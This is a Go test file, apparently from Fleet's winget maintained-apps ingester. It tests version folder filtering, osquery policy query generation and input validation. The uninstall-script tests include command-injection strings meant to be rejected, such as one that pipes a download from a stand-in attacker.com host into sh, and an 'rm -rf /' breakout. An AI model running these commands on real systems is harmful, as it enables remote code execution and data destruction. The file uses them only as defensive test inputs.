package winget

import (
	"context"
	"encoding/json"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"os"
	"path"
	"sync"
	"testing"

	maintained_apps "github.com/fleetdm/fleet/v4/ee/maintained-apps"
	"github.com/fleetdm/fleet/v4/server/ptr"
	"github.com/google/go-github/v93/github"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"gopkg.in/yaml.v2"
)

func TestWingetVersionManifestDirs(t *testing.T) {
	dir := func(name string) *github.RepositoryContent {
		return &github.RepositoryContent{Name: &name, Type: ptr.String("dir")}
	}
	file := func(name string) *github.RepositoryContent {
		return &github.RepositoryContent{Name: &name, Type: ptr.String("file")}
	}
	in := []*github.RepositoryContent{
		dir("Portable"),
		dir("0.9.6"),
		dir("0.20.4"),
		file("README.md"),
	}
	got := wingetVersionManifestDirs(in)
	require.Len(t, got, 2)
	assert.Equal(t, "0.9.6", got[0].GetName())
	assert.Equal(t, "0.20.4", got[1].GetName())

	// Legacy year-only folders (e.g. Microsoft.Office keeps "2010" alongside
	// its current "16.0.x" versions) must be excluded so they don't outrank
	// real versions in the descending version sort.
	in = []*github.RepositoryContent{
		dir("2010"),
		dir("16.0.19822.20114"),
		dir("16.0.19929.20062"),
	}
	got = wingetVersionManifestDirs(in)
	require.Len(t, got, 2)
	assert.Equal(t, "16.0.19822.20114", got[0].GetName())
	assert.Equal(t, "16.0.19929.20062", got[1].GetName())
}

func TestFuzzyMatchUnmarshalJSON(t *testing.T) {
	tests := []struct {
		name        string
		input       string
		wantEnabled bool
		wantCustom  string
		wantErr     bool
	}{
		{
			name:        "boolean true",
			input:       `{"fuzzy_match_name": true}`,
			wantEnabled: true,
			wantCustom:  "",
		},
		{
			name:        "boolean false",
			input:       `{"fuzzy_match_name": false}`,
			wantEnabled: false,
			wantCustom:  "",
		},
		{
			name:        "omitted defaults to disabled",
			input:       `{}`,
			wantEnabled: false,
			wantCustom:  "",
		},
		{
			name:        "custom LIKE pattern string",
			input:       `{"fuzzy_match_name": "Mozilla Firefox % ESR %"}`,
			wantEnabled: true,
			wantCustom:  "Mozilla Firefox % ESR %",
		},
		{
			name:        "empty string treated as disabled",
			input:       `{"fuzzy_match_name": ""}`,
			wantEnabled: false,
			wantCustom:  "",
		},
		{
			name:    "invalid type (number)",
			input:   `{"fuzzy_match_name": 42}`,
			wantErr: true,
		},
		{
			name:    "invalid type (array)",
			input:   `{"fuzzy_match_name": [1,2]}`,
			wantErr: true,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			var out struct {
				FuzzyMatchName fuzzyMatch `json:"fuzzy_match_name"`
			}
			err := json.Unmarshal([]byte(tt.input), &out)
			if tt.wantErr {
				require.Error(t, err)
				return
			}
			require.NoError(t, err)
			assert.Equal(t, tt.wantEnabled, out.FuzzyMatchName.Enabled)
			assert.Equal(t, tt.wantCustom, out.FuzzyMatchName.Custom)
		})
	}
}

func TestSetUpExistsQuery(t *testing.T) {
	tests := []struct {
		name      string
		fuzzy     fuzzyMatch
		appName   string
		publisher string
		want      maintained_apps.FMAQueries
	}{
		{
			name:      "exact match (fuzzy disabled)",
			fuzzy:     fuzzyMatch{Enabled: false, Custom: ""},
			appName:   "Mozilla Firefox",
			publisher: "Mozilla",
			want: maintained_apps.FMAQueries{
				Exists: "SELECT 1 FROM programs WHERE name = 'Mozilla Firefox' AND publisher = 'Mozilla';",
			},
		},
		{
			name:      "fuzzy enabled without custom pattern",
			fuzzy:     fuzzyMatch{Enabled: true, Custom: ""},
			appName:   "Mozilla Firefox",
			publisher: "Mozilla",
			want: maintained_apps.FMAQueries{
				Exists: "SELECT 1 FROM programs WHERE name LIKE 'Mozilla Firefox %' AND publisher = 'Mozilla';",
			},
		},
		{
			name:      "custom fuzzy pattern",
			fuzzy:     fuzzyMatch{Enabled: true, Custom: "Mozilla Firefox % ESR %"},
			appName:   "Mozilla Firefox",
			publisher: "Mozilla",
			want: maintained_apps.FMAQueries{
				Exists: "SELECT 1 FROM programs WHERE name LIKE 'Mozilla Firefox % ESR %' AND publisher = 'Mozilla';",
			},
		},
		{
			name:      "exact match escapes single quotes in name",
			fuzzy:     fuzzyMatch{Enabled: false, Custom: ""},
			appName:   "O'Reilly App",
			publisher: "O'Reilly Media",
			want: maintained_apps.FMAQueries{
				Exists: "SELECT 1 FROM programs WHERE name = 'O''Reilly App' AND publisher = 'O''Reilly Media';",
			},
		},
		{
			name:      "fuzzy enabled escapes single quotes in name",
			fuzzy:     fuzzyMatch{Enabled: true, Custom: ""},
			appName:   "O'Reilly App",
			publisher: "O'Reilly Media",
			want: maintained_apps.FMAQueries{
				Exists: "SELECT 1 FROM programs WHERE name LIKE 'O''Reilly App %' AND publisher = 'O''Reilly Media';",
			},
		},
		{
			name:      "custom pattern escapes single quotes",
			fuzzy:     fuzzyMatch{Enabled: true, Custom: "O'Reilly % Edition"},
			appName:   "O'Reilly App",
			publisher: "O'Reilly Media",
			want: maintained_apps.FMAQueries{
				Exists: "SELECT 1 FROM programs WHERE name LIKE 'O''Reilly % Edition' AND publisher = 'O''Reilly Media';",
			},
		},
		{
			name:      "empty name and publisher exact match",
			fuzzy:     fuzzyMatch{Enabled: false, Custom: ""},
			appName:   "",
			publisher: "",
			want: maintained_apps.FMAQueries{
				Exists: "SELECT 1 FROM programs WHERE name = '' AND publisher = '';",
			},
		},
		{
			name:      "custom pattern takes precedence over Enabled flag",
			fuzzy:     fuzzyMatch{Enabled: false, Custom: "Custom Pattern %"},
			appName:   "Ignored Name",
			publisher: "Some Publisher",
			want: maintained_apps.FMAQueries{
				Exists: "SELECT 1 FROM programs WHERE name LIKE 'Custom Pattern %' AND publisher = 'Some Publisher';",
			},
		},
		{
			name:      "multiple single quotes in name",
			fuzzy:     fuzzyMatch{Enabled: false, Custom: ""},
			appName:   "It's a 'test' app",
			publisher: "Pub",
			want: maintained_apps.FMAQueries{
				Exists: "SELECT 1 FROM programs WHERE name = 'It''s a ''test'' app' AND publisher = 'Pub';",
			},
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := setUpExistsQuery(tt.fuzzy, tt.appName, tt.publisher)
			assert.Equal(t, tt.want, got)
		})
	}
}

func TestBuildUpgradeCodeBasedUninstallScript(t *testing.T) {
	tests := []struct {
		name        string
		upgradeCode string
		wantErr     bool
		errContains string
	}{
		{
			name:        "valid GUID upgrade code",
			upgradeCode: "{12345678-1234-1234-1234-123456789012}",
			wantErr:     false,
		},
		{
			name:        "valid simple upgrade code",
			upgradeCode: "SomeUpgradeCode-1.0",
			wantErr:     false,
		},
		{
			name:        "malicious upgrade code with command substitution",
			upgradeCode: "legit$(curl attacker.com/s|sh)",
			wantErr:     true,
			errContains: "contains invalid characters",
		},
		{
			name:        "malicious upgrade code with backticks",
			upgradeCode: "legit`curl attacker.com`",
			wantErr:     true,
			errContains: "contains invalid characters",
		},
		{
			name:        "malicious upgrade code with single quote breakout",
			upgradeCode: "code'; rm -rf /; echo '",
			wantErr:     true,
			errContains: "contains invalid characters",
		},
		{
			name:        "malicious upgrade code with semicolon",
			upgradeCode: "code;whoami",
			wantErr:     true,
			errContains: "contains invalid characters",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result, err := buildUpgradeCodeBasedUninstallScript(tt.upgradeCode)
			if tt.wantErr {
				require.Error(t, err)
				assert.Contains(t, err.Error(), tt.errContains)
				assert.Empty(t, result)
			} else {
				require.NoError(t, err)
				assert.NotEmpty(t, result)
				// Verify the upgrade code appears in single quotes
				assert.Contains(t, result, "'"+tt.upgradeCode+"'")
			}
		})
	}
}

func TestPreProcessUninstallScript(t *testing.T) {
	tests := []struct {
		name            string
		uninstallScript string
		productCode     string
		wantErr         bool
		errContains     string
	}{
		{
			name:            "valid GUID product code",
			uninstallScript: `msiexec /x "$PACKAGE_ID" /quiet`,
			productCode:     "{12345678-1234-1234-1234-123456789012}",
			wantErr:         false,
		},
		{
			name:            "valid simple product code",
			uninstallScript: `msiexec /x "$PACKAGE_ID" /quiet`,
			productCode:     "SomeProduct-1.0",
			wantErr:         false,
		},
		{
			name:            "malicious product code with command substitution",
			uninstallScript: `msiexec /x "$PACKAGE_ID" /quiet`,
			productCode:     "legit$(curl attacker.com/s|sh)",
			wantErr:         true,
			errContains:     "contains invalid characters",
		},
		{
			name:            "malicious product code with backticks",
			uninstallScript: `msiexec /x "$PACKAGE_ID" /quiet`,
			productCode:     "legit`curl attacker.com`",
			wantErr:         true,
			errContains:     "contains invalid characters",
		},
		{
			name:            "malicious product code with single quote breakout",
			uninstallScript: `msiexec /x "$PACKAGE_ID" /quiet`,
			productCode:     "code'; rm -rf /; echo '",
			wantErr:         true,
			errContains:     "contains invalid characters",
		},
		{
			name:            "malicious product code with pipe",
			uninstallScript: `msiexec /x "$PACKAGE_ID" /quiet`,
			productCode:     "code|whoami",
			wantErr:         true,
			errContains:     "contains invalid characters",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result, err := preProcessUninstallScript(tt.uninstallScript, tt.productCode)
			if tt.wantErr {
				require.Error(t, err)
				assert.Contains(t, err.Error(), tt.errContains)
				assert.Empty(t, result)
			} else {
				require.NoError(t, err)
				assert.NotEmpty(t, result)
				// Verify the product code appears in single quotes
				assert.Contains(t, result, "'"+tt.productCode+"'")
			}
		})
	}
}

func TestIngestValidations(t *testing.T) {
	ctx := context.Background()
	tempDir := t.TempDir()

	testInstallScriptContents := "this is a test install script"
	require.NoError(t, os.WriteFile(path.Join(tempDir, "install_script.ps1"), []byte(testInstallScriptContents), 0644))

	testUninstallScriptContents := "this is a test uninstall script"
	require.NoError(t, os.WriteFile(path.Join(tempDir, "uninstall_script.ps1"), []byte(testUninstallScriptContents), 0644))

	cases := []struct {
		name                string
		wantErr             string
		wantExists          string
		wantPatched         string
		wantPatchedContains string
		wantOpen            string
		inputApp            inputApp
		cfg                 serverConfig
	}{
		{
			name:       "valid",
			wantErr:    "",
			wantExists: "SELECT 1 FROM programs WHERE name = 'Foo' AND publisher = 'Bar, Inc.';",
			inputApp: inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				InstallerArch:       "x64",
				Slug:                "foo/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "msi",
				InstallerScope:      "machine",
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
			},
		},
		{
			name: "use display version for patch",
			// PackageVersion is "1.0" but the registry DisplayVersion is
			// "1.0.150.0"; the patch policy must compare against the latter.
			wantPatchedContains: "version_compare(version, '1.0.150.0')",
			inputApp: inputApp{
				Name:                      "Foo",
				UniqueIdentifier:          "Foo",
				PackageIdentifier:         "Foo",
				InstallerArch:             "x64",
				Slug:                      "foo/windows",
				InstallScriptPath:         path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath:       path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:             "msi",
				InstallerScope:            "machine",
				UseDisplayVersionForPatch: true,
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
				displayVersion:    "1.0.150.0",
			},
		},
		{
			name:    "use display version for patch with no display version",
			wantErr: "no DisplayVersion found",
			inputApp: inputApp{
				Name:                      "Foo",
				UniqueIdentifier:          "Foo",
				PackageIdentifier:         "Foo",
				InstallerArch:             "x64",
				Slug:                      "foo/windows",
				InstallScriptPath:         path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath:       path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:             "msi",
				InstallerScope:            "machine",
				UseDisplayVersionForPatch: true,
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
			},
		},
		{
			name:                "use display version when listed",
			wantPatchedContains: "version_compare(version, '1.0.150.0')",
			inputApp: inputApp{
				Name:                        "Foo",
				UniqueIdentifier:            "Foo",
				PackageIdentifier:           "Foo",
				InstallerArch:               "x64",
				Slug:                        "foo/windows",
				InstallScriptPath:           path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath:         path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:               "msi",
				InstallerScope:              "machine",
				UseDisplayVersionWhenListed: true,
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
				displayVersion:    "1.0.150.0",
			},
		},
		{
			name:                "use display version when listed falls back to package version",
			wantPatchedContains: "version_compare(version, '1.0')",
			inputApp: inputApp{
				Name:                        "Foo",
				UniqueIdentifier:            "Foo",
				PackageIdentifier:           "Foo",
				InstallerArch:               "x64",
				Slug:                        "foo/windows",
				InstallScriptPath:           path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath:         path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:               "msi",
				InstallerScope:              "machine",
				UseDisplayVersionWhenListed: true,
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
			},
		},
		{
			name:    "enricher failure stops ingestion",
			wantErr: "enriching manifest",
			inputApp: inputApp{
				Name:                "Sublime Text",
				UniqueIdentifier:    "Sublime Text",
				PackageIdentifier:   "Foo",
				InstallerArch:       "x64",
				Slug:                "sublime-text/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "exe",
				InstallerScope:      "machine",
			},
			cfg: serverConfig{
				installerType:  "exe",
				installerScope: "machine",
				installerArch:  "x64",
				installerURL:   "https://download.sublimetext.com/latest/windows",
			},
		},
		{
			name: "arm64 scopes policy queries to ARM hosts",
			// An arm64 build can't run on x64, so both policy queries pass on non-ARM
			// hosts. The open query runs only on a host already queued, so it is unscoped.
			wantExists:  "SELECT 1 WHERE EXISTS (SELECT 1 FROM programs WHERE name = 'Foo' AND publisher = 'Bar, Inc.') OR NOT EXISTS (SELECT 1 FROM system_info WHERE cpu_type LIKE 'ARM%');",
			wantPatched: "SELECT 1 WHERE EXISTS (SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM programs WHERE name = 'Foo' AND publisher = 'Bar, Inc.' AND version_compare(version, '1.0') < 0)) OR NOT EXISTS (SELECT 1 FROM system_info WHERE cpu_type LIKE 'ARM%');",
			inputApp: inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				InstallerArch:       "arm64",
				Slug:                "foo-arm64/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "msi",
				InstallerScope:      "machine",
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "arm64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
			},
		},
		{
			name: "ignore upgrade code",
			inputApp: inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				InstallerArch:       "x64",
				Slug:                "foo/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "msi",
				InstallerScope:      "machine",
				IgnoreUpgradeCode:   true,
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
			},
		},
		{
			// An exe bootstrapper that installs an MSI: the manifest lists no UpgradeCode.
			name: "upgrade code from input for exe installer",
			inputApp: inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				InstallerArch:       "x64",
				Slug:                "foo/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "exe",
				InstallerScope:      "machine",
				UpgradeCode:         "{AC76BA86-0000-0000-7760-7E8A45000000}",
			},
			cfg: serverConfig{
				installerType:  "exe",
				installerScope: "machine",
				installerArch:  "x64",
				installerURL:   "https://example.com/foo_installer.exe",
			},
		},
		{
			name: "upgrade code from input overrides manifest",
			inputApp: inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				InstallerArch:       "x64",
				Slug:                "foo/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "msi",
				InstallerScope:      "machine",
				UpgradeCode:         "{AC76BA86-0000-0000-7760-7E8A45000000}",
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
			},
		},
		{
			name:    "upgrade code from input must be a braced GUID",
			wantErr: "isn't a braced GUID",
			inputApp: inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				InstallerArch:       "x64",
				Slug:                "foo/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "exe",
				InstallerScope:      "machine",
				UpgradeCode:         "AC76BA86-0000-0000-7760-7E8A45000000",
			},
			cfg: serverConfig{
				installerType:  "exe",
				installerScope: "machine",
				installerArch:  "x64",
				installerURL:   "https://example.com/foo_installer.exe",
			},
		},
		{
			name:    "upgrade code from input conflicts with ignore upgrade code",
			wantErr: "can't both be set",
			inputApp: inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				InstallerArch:       "x64",
				Slug:                "foo/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "msi",
				InstallerScope:      "machine",
				UpgradeCode:         "{AC76BA86-0000-0000-7760-7E8A45000000}",
				IgnoreUpgradeCode:   true,
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
			},
		},
		{
			// winget manifests sometimes mislabel an exe installer as "portable".
			name:       "portable installer type falls back to the URL extension",
			wantExists: "SELECT 1 FROM programs WHERE name = 'Foo' AND publisher = 'Bar, Inc.';",
			inputApp: inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				InstallerArch:       "x64",
				Slug:                "foo/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "exe",
				InstallerScope:      "machine",
			},
			cfg: serverConfig{
				installerType:  "portable",
				installerScope: "machine",
				installerArch:  "x64",
				installerURL:   "https://example.com/foo_installer.exe",
			},
		},
		{
			name:       "vendor installer type is read from a SourceForge download URL",
			wantExists: "SELECT 1 FROM programs WHERE name = 'Foo' AND publisher = 'Bar, Inc.';",
			inputApp: inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				InstallerArch:       "x64",
				Slug:                "foo/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "exe",
				InstallerScope:      "machine",
			},
			cfg: serverConfig{
				installerType:  "inno",
				installerScope: "machine",
				installerArch:  "x64",
				installerURL:   "https://sourceforge.net/projects/foo/files/1.0/foo.exe/download",
			},
		},
		{
			name:       "portable manifest type defers to the per-installer type",
			wantExists: "SELECT 1 FROM programs WHERE name = 'Foo' AND publisher = 'Bar, Inc.';",
			inputApp: inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				InstallerArch:       "x64",
				Slug:                "foo/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "exe",
				InstallerScope:      "machine",
			},
			cfg: serverConfig{
				installerType:      "portable",
				installerEntryType: "exe",
				installerScope:     "machine",
				installerArch:      "x64",
				installerURL:       "https://example.com/foo_installer",
			},
		},
		{
			name:    "wrong installer type",
			wantErr: "failed to find installer for app",
			inputApp: inputApp{
				Name:              "Foo",
				UniqueIdentifier:  "Foo",
				PackageIdentifier: "Foo",
				InstallerArch:     "x64",
				Slug:              "foo/windows",
				InstallerType:     "exe",
				InstallerScope:    "machine",
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi", // mismatch here
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
			},
		},
		{
			name:     "open process names",
			wantOpen: "SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) IN ('foo64.exe','foo-helper.exe'));",
			inputApp: inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				InstallerArch:       "x64",
				Slug:                "foo/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "msi",
				InstallerScope:      "machine",
				OpenProcessNames:    []string{"Foo64.exe", "foo-helper.exe"},
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
			},
		},
		{
			name:     "node.js open query scoped to its install dir",
			wantOpen: `SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) = 'node.exe' AND LOWER(path) LIKE '%\nodejs\node.exe');`,
			inputApp: inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				InstallerArch:       "x64",
				Slug:                "nodejs/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "msi",
				InstallerScope:      "machine",
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
			},
		},
		{
			name:     "Devolutions Launcher open query scoped to its install dir",
			wantOpen: `SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) IN ('launcher.exe','launcher_x64.exe','launcher_arm64.exe') AND LOWER(path) LIKE '%\devolutions\launcher\%');`,
			inputApp: inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				InstallerArch:       "x64",
				Slug:                "devolutions-launcher/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "msi",
				InstallerScope:      "machine",
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
			},
		},
		{
			name:     "python open query scoped to its install dir",
			wantOpen: `SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) IN ('python.exe','pythonw.exe') AND LOWER(path) LIKE '%\python313-arm64\%');`,
			inputApp: inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				InstallerArch:       "x64",
				Slug:                "python-3.13-arm64/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "msi",
				InstallerScope:      "machine",
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
			},
		},
		{
			name:     "node.js 22 open query scoped to its install dir",
			wantOpen: `SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) = 'node.exe' AND LOWER(path) LIKE '%\nodejs\node.exe');`,
			inputApp: inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				InstallerArch:       "x64",
				Slug:                "nodejs-22/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "msi",
				InstallerScope:      "machine",
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
			},
		},
		{
			name:     "node.js 24 open query scoped to its install dir",
			wantOpen: `SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) = 'node.exe' AND LOWER(path) LIKE '%\nodejs\node.exe');`,
			inputApp: inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				InstallerArch:       "x64",
				Slug:                "nodejs-24/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "msi",
				InstallerScope:      "machine",
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
			},
		},
		{
			name:        "devin desktop patched query flags legacy windsurf",
			wantExists:  "SELECT 1 FROM programs WHERE name = 'Devin' AND publisher = 'Codeium';",
			wantPatched: "SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM programs WHERE publisher = 'Codeium' AND (name = 'Windsurf' OR (name = 'Devin' AND version_compare(version, '1.0') < 0)));",
			wantOpen:    "SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) IN ('devin.exe','windsurf.exe'));",
			inputApp: inputApp{
				Name:                "Devin Desktop",
				UniqueIdentifier:    "Devin",
				PackageIdentifier:   "Foo",
				ProgramPublisher:    "Codeium",
				InstallerArch:       "x64",
				Slug:                "devin-desktop/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "msi",
				InstallerScope:      "machine",
				OpenProcessNames:    []string{"Devin.exe", "Windsurf.exe"},
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
			},
		},
		{
			name:        "side-by-side releases count the newest copy as patched",
			wantExists:  "SELECT 1 FROM programs WHERE name LIKE 'KiCad %' AND publisher = 'KiCad';",
			wantPatched: "SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM programs WHERE name LIKE 'KiCad %' AND publisher = 'KiCad') OR EXISTS (SELECT 1 FROM programs WHERE name LIKE 'KiCad %' AND publisher = 'KiCad' AND version_compare(version, '1.0') >= 0);",
			wantOpen:    "SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) = 'kicad.exe');",
			inputApp: inputApp{
				Name:                "KiCad",
				UniqueIdentifier:    "KiCad",
				PackageIdentifier:   "Foo",
				ProgramPublisher:    "KiCad",
				FuzzyMatchName:      fuzzyMatch{Enabled: true},
				InstallerArch:       "x64",
				Slug:                "kicad/windows",
				InstallScriptPath:   path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath: path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:       "msi",
				InstallerScope:      "machine",
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
				upgradeCode:       "{ABCDEF}",
			},
		},
		{
			name:    "open process names with prefix",
			wantErr: "can't both be set",
			inputApp: inputApp{
				Name:                  "Foo",
				UniqueIdentifier:      "Foo",
				PackageIdentifier:     "Foo",
				InstallerArch:         "x64",
				Slug:                  "foo/windows",
				InstallScriptPath:     path.Join(tempDir, "install_script.ps1"),
				UninstallScriptPath:   path.Join(tempDir, "uninstall_script.ps1"),
				InstallerType:         "msi",
				InstallerScope:        "machine",
				OpenProcessNames:      []string{"foo64.exe"},
				OpenProcessNamePrefix: "foo",
			},
			cfg: serverConfig{
				productCode:       "{ABCDEF}",
				installerType:     "msi",
				installerScope:    "machine",
				installerArch:     "x64",
				installerProdCode: "{ACBDEF}",
